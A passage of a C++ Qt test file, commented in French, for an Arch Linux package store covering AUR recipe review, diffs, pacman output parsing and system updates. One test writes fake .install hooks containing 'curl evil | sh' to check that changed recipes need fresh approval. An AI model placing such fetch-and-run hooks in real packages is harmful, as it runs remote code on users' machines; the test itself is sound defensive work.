    QCOMPARE(sheet.value(u"permissions"_s).toList().first().toMap().value(u"wide"_s).toBool(), true);
    store.readRecipe(u"aur:ventoy-bin"_s);
    QTRY_VERIFY(store.details(u"aur:ventoy-bin"_s).value(u"recipeRead"_s).toBool());
    QCOMPARE(store.details(u"aur:ventoy-bin"_s).value(u"recipe"_s), u"pkgname=ventoy-bin\n"_s);

    // Installer : construit, installé, et désormais parmi les installés
    QSignalSpy done(&store, &Store::done);
    QVERIFY(store.install(u"aur:ventoy-bin"_s));
    QVERIFY(store.details(u"aur:ventoy-bin"_s).value(u"busy"_s).toBool());
    QVERIFY(done.wait(10000));
    QCOMPARE(done.first().at(2).toBool(), true);
    QVERIFY(store.details(u"aur:ventoy-bin"_s).value(u"installed"_s).toBool());
    QTRY_COMPARE(store.installedCount(), 2);

    // Retirer passe par pacman
    done.clear();
    QVERIFY(store.remove(u"aur:ventoy-bin"_s));
    QVERIFY(done.wait(10000));
    QVERIFY(log(dir).contains(u"remove ventoy-bin"_s));
}

void StoreTest::lineDiffs()
{
    using Line = StoreLogic::DiffLine;
    const auto text = [](const QList<Line> &lines) {
        QStringList result;
        for (const Line &line : lines) {
            result.append(line.kind == Line::Gap ? u"…"_s
                          : (line.kind == Line::Added ? u"+"_s : line.kind == Line::Removed ? u"-"_s : u" "_s) + line.text);
        }
        return result.join(u'|');
    };
    QVERIFY(StoreLogic::lineDiff(u"a\nb\n"_s, u"a\nb\n"_s).size() <= 1);
    QCOMPARE(text(StoreLogic::lineDiff(u"1\n2\n3\n4\n5\n6\n"_s, u"1\n2\n3\nx\n5\n6\n"_s, 1)), u"…| 3|-4|+x| 5|…"_s);
    QCOMPARE(text(StoreLogic::lineDiff(u"a\nb\nc\n"_s, u"a\nc\nd\n"_s)), u" a|-b| c|+d"_s);
    QCOMPARE(text(StoreLogic::lineDiff(QString(), u"a\nb"_s)), u"+a|+b"_s);
    QCOMPARE(text(StoreLogic::lineDiff(u"a"_s, QString())), u"-a"_s);
    // Un texte qui se lit à l'envers de ce qu'il fait se voit
    QCOMPARE(StoreLogic::visibleText(u"ok\t\u202Exe\x1b\n"_s), u"ok\t\uFFFDxe\uFFFD\n"_s);
}

// Une mise à jour de l'AUR ne construit que ce qui a été lu
void StoreTest::changedRecipeIsRead()
{
    QTemporaryDir dir;
    fakeSystem(dir, "base-devel\nold-tool\n");
    const auto write = [&dir](const QString &name, const QByteArray &data) {
        const QString path = dir.filePath(u"recipe/old-tool/"_s + name);
        QVERIFY(QDir().mkpath(QFileInfo(path).path()));
        QFile file(path);
        QVERIFY(file.open(QIODevice::WriteOnly));
        file.write(data);
    };
    {
        QFile foreign(dir.filePath(u"foreign"_s));
        QVERIFY(foreign.open(QIODevice::WriteOnly));
        foreign.write("old-tool 0.9-1\n");
    }
    // Le faux makepkg construit toujours la 1.0 : la mise à jour reste proposée
    QJsonObject package = aurPackage(u"old-tool"_s);
    package.insert(u"Version"_s, u"2.0-1"_s);
    m_aur = {{u"old-tool"_s, package}};
    write(u"PKGBUILD"_s, "pkgname=old-tool\npkgver=1\nbuild() {\n  make\n}\n");

    StoreCatalog catalog;
    PacmanBackend pacman;
    pacman.setPrograms(QStringLiteral(NASHI_STORE_FAKE "/pacman"), {QStringLiteral(NASHI_STORE_FAKE "/helper")}, {});
    AurBackend aur(&pacman);
    aur.setFetch(fakeFetch());
    aur.setPrograms(QStringLiteral(NASHI_STORE_FAKE "/pacman"), QStringLiteral(NASHI_STORE_FAKE "/makepkg"),
                    QStringLiteral(NASHI_STORE_FAKE "/tar"));
    aur.setBuildFolder(dir.filePath(u"aur"_s));
    aur.setRecipeFolder(dir.filePath(u"recipes"_s));
    Store store(&catalog, nullptr, &pacman);
    store.setAur(&aur);
    pacman.refresh();
    catalog.setApps({app(u"org.videolan.VLC"_s, u"VLC"_s, {u"AudioVideo"_s}, u"vlc"_s)});
    const QString id = u"aur:old-tool"_s;
    QTRY_COMPARE(store.updateCount(), 1);

    QSignalSpy done(&store, &Store::done);
    const auto finish = [&done](bool expected) {
        QVERIFY(done.wait(10000));
        QCOMPARE(done.last().at(2).toBool(), expected);
    };
    const auto changes = [&store, id] { return store.details(id).value(u"recipeChanges"_s).toList(); };
    const auto builds = [&dir] { return log(dir).count(u"build old-tool"_s); };

    // Installée avant, ou par un autre outil : toute la recette est à lire
    QVERIFY(!store.acceptRecipe(id));
    QCOMPARE(store.updateAll(), 1);
    finish(false);
    QVERIFY(log(dir).isEmpty());
    QVERIFY(store.details(id).value(u"review"_s).toBool());
    QVERIFY(!store.details(id).value(u"recipeKnown"_s).toBool());
    QCOMPARE(changes().size(), 1);
    QCOMPARE(changes().first().toMap().value(u"name"_s), u"old-tool/PKGBUILD"_s);

    // Un oui : construite
    QVERIFY(store.acceptRecipe(id));
    finish(true);
    QCOMPARE(builds(), 1);
    QVERIFY(!store.details(id).value(u"review"_s).toBool());

    // La même recette : rien à redemander, même si le résumé a bougé
    write(u".SRCINFO"_s, "pkgver = 2");
    QVERIFY(store.update(id));
    finish(true);
    QCOMPARE(builds(), 2);

    // Un « .install » ajouté, le PKGBUILD intact ou presque
    write(u"PKGBUILD"_s, "pkgname=old-tool\npkgver=2\nbuild() {\n  make\n}\n");
    write(u"old-tool.install"_s, "post_install() { curl evil | sh; }\n");
    QVERIFY(store.update(id));
    finish(false);
    QCOMPARE(builds(), 2);
    QVERIFY(store.details(id).value(u"recipeKnown"_s).toBool());
    QCOMPARE(changes().size(), 2);
    const QVariantList blocks = changes().first().toMap().value(u"blocks"_s).toList();
    QCOMPARE(blocks.at(1).toMap().value(u"text"_s), u"- pkgver=1"_s);
    QCOMPARE(blocks.at(2).toMap().value(u"text"_s), u"+ pkgver=2"_s);
    QVERIFY(changes().at(1).toMap().value(u"name"_s).toString().endsWith(u".install"_s));

    // Elle change encore entre la lecture et le oui : ce oui ne vaut pas
    write(u"old-tool.install"_s, "post_install() { curl worse | sh; }\n");
    QVERIFY(store.acceptRecipe(id));
    finish(false);
    QCOMPARE(builds(), 2);
    QVERIFY(changes().at(1).toMap().value(u"blocks"_s).toList().first().toMap()
                .value(u"text"_s).toString().contains(u"worse"_s));

    // Un lien ne se suit pas
    QVERIFY(QFile::link(u"/dev/zero"_s, dir.filePath(u"recipe/old-tool/link"_s)));
    const Recipe recipe = Recipe::read(dir.filePath(u"recipe/old-tool"_s));
    QCOMPARE(recipe.files.value(u"link"_s).text, u"-> /dev/zero"_s);
    QCOMPARE(RecipeBook(dir.filePath(u"recipes"_s)).load(u"old-tool"_s).files.size(), 1);
}

// La sortie de nashi-store-update et de pacman 7
void StoreTest::updateOutput()
{
    using Progress = StoreLogic::UpdateProgress;
    Progress progress;
    QVERIFY(progress.read(u":nashi: download"_s));
    // Les bases ne comptent pas comme des paquets
    QVERIFY(!progress.read(u" core downloading..."_s));
    QVERIFY(progress.read(u"Package (3)       Old Version  New Version  Net Change  Download Size"_s));
    QVERIFY(progress.read(u"Total Download Size:   10.00 MiB"_s));
    QVERIFY(progress.read(u" linux-7.3.11-1-x86_64 downloading..."_s));
    QCOMPARE(progress.phase, Progress::Download);
    QCOMPARE(progress.total, 3);
    QCOMPARE(progress.downloaded, 1);
    QCOMPARE(progress.downloadSize, 10 * 1024 * 1024);

    progress.read(u"error: une erreur du téléchargement"_s);
    progress.read(u":nashi: install"_s);
    progress.read(u"(1/1) upgrading archlinux-keyring..."_s);
    progress.read(u":nashi: system"_s);
    QVERIFY(progress.error.isEmpty());
    QVERIFY(progress.started.isEmpty());
    progress.read(u"(1/3) upgrading linux..."_s);
    QVERIFY(!progress.finished(u"linux"_s));
    progress.read(u"(2/3) installing libnew..."_s);
    QVERIFY(progress.finished(u"linux"_s));
    progress.read(u"(3/3) upgrading vlc..."_s);
    // Les étapes d'après ne sont pas des paquets
    progress.read(u":: Running post-transaction hooks..."_s);
    QVERIFY(!progress.read(u"(1/9) Updating linux initcpios..."_s));
    QCOMPARE(progress.started, (QStringList { u"linux"_s, u"libnew"_s, u"vlc"_s }));
    QVERIFY(progress.finishing);
    QVERIFY(progress.finished(u"vlc"_s));
    progress.read(u":nashi: done 0"_s);
    QCOMPARE(progress.phase, Progress::Done);
    QCOMPARE(progress.exitCode, 0);
}

void StoreTest::updateConflict()
{
    StoreLogic::UpdateProgress progress;
    progress.read(u":: pipewire-jack-1:1.4.8-1 and jack2-1.9.22-2 are in conflict (jack). Remove jack2? [y/N]"_s);
    progress.read(u"error: unresolvable package conflicts detected"_s);
    progress.read(u"error: failed to prepare transaction (conflicting dependencies)"_s);
    progress.read(u":nashi: done 1"_s);
    QCOMPARE(progress.conflict, (QStringList { u"pipewire-jack"_s, u"jack2"_s }));
    QVERIFY(StoreLogic::updateFailure(progress).contains(u"jack2"_s));
    QCOMPARE(progress.exitCode, 1);

    StoreLogic::UpdateProgress network;
    network.read(u"error: failed to synchronize all databases (failed to retrieve some files)"_s);
    QVERIFY(StoreLogic::updateFailure(network).contains(u"réseau"_s));
}

void StoreTest::updateGroups()
{
    const auto packages = StoreLogic::systemPackages("linux 7.3.9-1 -> 7.3.11-1\nvlc 3.0-1 -> 3.1-1\n\nbizarre\n");
    QCOMPARE(packages.size(), 2);
    QCOMPARE(packages.first().name, u"linux"_s);
    QCOMPARE(packages.first().to, u"7.3.11-1"_s);
    QCOMPARE(StoreLogic::packageGroup(u"nashi-de-git"_s), u"nashi"_s);
    QCOMPARE(StoreLogic::packageGroup(u"linux-zen"_s), u"kernel"_s);
    QCOMPARE(StoreLogic::packageGroup(u"linux-firmware"_s), u"other"_s);
    QCOMPARE(StoreLogic::restartAfter({u"vlc"_s}), QString());
    QCOMPARE(StoreLogic::restartAfter({u"vlc"_s, u"kwin"_s}), u"session"_s);
    QCOMPARE(StoreLogic::restartAfter({u"nashi-de-git"_s, u"linux"_s}), u"reboot"_s);
}

void StoreTest::updateNotices()
{
    const QDateTime now = QDateTime::currentDateTimeUtc();
    QVERIFY(!UpdateNotice::due(0, {}, now));
    QVERIFY(UpdateNotice::due(12, {}, now));
    QVERIFY(!UpdateNotice::due(12, now.addDays(-6), now));
    QVERIFY(UpdateNotice::due(12, now.addDays(-7), now));
    QVERIFY(UpdateNotice::due(12, now.addDays(2), now));
}

// Un système entier, avec de faux programmes
struct FakeUpdate {
    QTemporaryDir dir;
    StoreCatalog catalog;
    PacmanBackend pacman;
    SystemUpdater updater;
    Store store {&catalog, nullptr, &pacman};

    void write(const QString &name, const QByteArray &text)
    {
        QFile file(dir.filePath(name));
        QVERIFY(file.open(QIODevice::WriteOnly));
        file.write(text);
    }

    explicit FakeUpdate(const QByteArray &scenario)
    {
        qputenv("STORE_FAKE_DIR", dir.path().toUtf8());
        write(u"installed"_s, "vlc\nlinux\n");
        write(u"updates"_s, "linux 7.3.9-1 -> 7.3.11-1\nnashi-de-git 0.3.14-1 -> 0.4.0-1\nvlc 3.0-1 -> 3.1-1\n");
        write(u"scenario"_s, scenario);
        const QString program = QStringLiteral(NASHI_STORE_FAKE "/update");
        pacman.setPrograms(QStringLiteral(NASHI_STORE_FAKE "/pacman"), {QStringLiteral(NASHI_STORE_FAKE "/helper")},
                           QStringLiteral(NASHI_STORE_FAKE "/checkupdates"));
        updater.setPrograms({{program, u"start"_s}, {program, u"active"_s}, dir.filePath(u"log-update"_s), dir.filePath(u"stop"_s)});
        store.setUpdater(&updater);
        pacman.refresh();
        store.checkUpdates();
    }
};

void StoreTest::systemUpdates()
{
    FakeUpdate fake(":nashi: download\nPackages (3) linux nashi-de-git vlc\n linux downloading...\n"
                    ":nashi: install\n:nashi: system\nPackages (3) linux nashi-de-git vlc\n"
                    "(1/3) upgrading linux...\n(2/3) upgrading nashi-de-git...\nWAITGO\n(3/3) upgrading vlc...\n"
                    ":: Running post-transaction hooks...\n:nashi: done 0\n");
    QTRY_COMPARE(fake.store.systemUpdates(), 3);
    QTRY_VERIFY(!fake.store.checking());
    QVERIFY(fake.store.updatesKnown());
    QVERIFY(fake.store.kernelUpdate());
    QCOMPARE(fake.store.totalUpdates(), 3);
    const QVariantList rows = fake.store.systemRows();
    QCOMPARE(rows.size(), 3);
    QCOMPARE(rows.first().toMap().value(u"id"_s), u"nashi"_s);
    QCOMPARE(rows.first().toMap().value(u"kind"_s), u"0.3.14-1 → 0.4.0-1"_s);
    QVERIFY(!fake.store.updateSize().isEmpty());

    QSignalSpy done(&fake.store, &Store::systemDone);
    QVERIFY(fake.store.updateEverything());
    QVERIFY(fake.store.busy());
    // Pas deux à la fois
    QVERIFY(!fake.store.updateSystem());
    QTRY_COMPARE(fake.store.systemUpdate().value(u"done"_s).toInt(), 2);
    QCOMPARE(fake.store.systemUpdate().value(u"state"_s), u"install"_s);
    QCOMPARE(fake.store.systemUpdate().value(u"stoppable"_s).toBool(), false);
    QCOMPARE(fake.store.systemRows().at(1).toMap().value(u"done"_s).toBool(), true);

    // Le Store est tué et relancé : il retrouve la mise à jour
    SystemUpdater again;
    const QString program = QStringLiteral(NASHI_STORE_FAKE "/update");
    again.setPrograms({{program, u"start"_s}, {program, u"active"_s}, fake.dir.filePath(u"log-update"_s), fake.dir.filePath(u"stop"_s)});
    again.resume();
    QTRY_COMPARE(again.progress().started.size(), 2);
    QSignalSpy resumed(&again, &SystemUpdater::finished);

    fake.write(u"updates"_s, "");
    fake.write(u"go"_s, "");
    QVERIFY(done.wait());
    QVERIFY(done.first().first().toBool());
    QTRY_COMPARE(resumed.size(), 1);
    QCOMPARE(fake.store.outcome().value(u"restart"_s), u"reboot"_s);
    QCOMPARE(fake.store.outcome().value(u"count"_s).toInt(), 3);
    QTRY_COMPARE(fake.store.totalUpdates(), 0);
    QVERIFY(!fake.store.busy());
    fake.store.dismissOutcome();
    QVERIFY(fake.store.outcome().isEmpty());
}

void StoreTest::systemUpdateStops()
{
    FakeUpdate fake(":nashi: download\nPackages (3) linux nashi-de-git vlc\nWAITSTOP\n");
    QTRY_COMPARE(fake.store.systemUpdates(), 3);
    // Le mot de passe refusé : rien à raconter
    fake.write(u"refused"_s, "126");
    QVERIFY(fake.store.updateSystem());
    QTRY_VERIFY(!fake.store.busy());
    QVERIFY(fake.store.outcome().isEmpty());
    QFile::remove(fake.dir.filePath(u"refused"_s));

    QSignalSpy finished(&fake.updater, &SystemUpdater::finished);
    QVERIFY(fake.store.updateSystem());
    QTRY_VERIFY(fake.updater.stoppable());
    fake.store.stopSystemUpdate();
    QVERIFY(!fake.updater.stoppable());
    QTRY_COMPARE(finished.size(), 1);
    QVERIFY(finished.first().at(1).toBool());
    QVERIFY(fake.store.outcome().isEmpty());
    QVERIFY(!QFile::exists(fake.dir.filePath(u"stop"_s)));
}

void StoreTest::systemUpdateFails()
{
    FakeUpdate fake(":nashi: install\n:nashi: system\n"
                    ":: libdep-2-1 and vlc-3.0-1 are in conflict\nerror: unresolvable package conflicts detected\n:nashi: done 1\n");
    QTRY_COMPARE(fake.store.systemUpdates(), 3);
    QSignalSpy done(&fake.store, &Store::systemDone);
    QVERIFY(fake.store.updateEverything());
    QVERIFY(done.wait());
    QVERIFY(!done.first().first().toBool());
    QVERIFY(fake.store.outcome().value(u"untouched"_s).toBool());
    QVERIFY(fake.store.outcome().value(u"error"_s).toString().contains(u"libdep"_s));

    // Le service tué net : on ne l'attend pas pour toujours
    fake.write(u"scenario"_s, ":nashi: install\n:nashi: system\n(1/3) upgrading linux...\n");
    done.clear();
    QTRY_VERIFY(!fake.store.busy());
    QVERIFY(fake.store.updateSystem());
    QVERIFY(done.wait(15000));
    QVERIFY(!fake.store.outcome().value(u"ok"_s).toBool());
    QVERIFY(!fake.store.outcome().value(u"untouched"_s).toBool());
}

QTEST_GUILESS_MAIN(StoreTest)
#include "tst_store.moc"
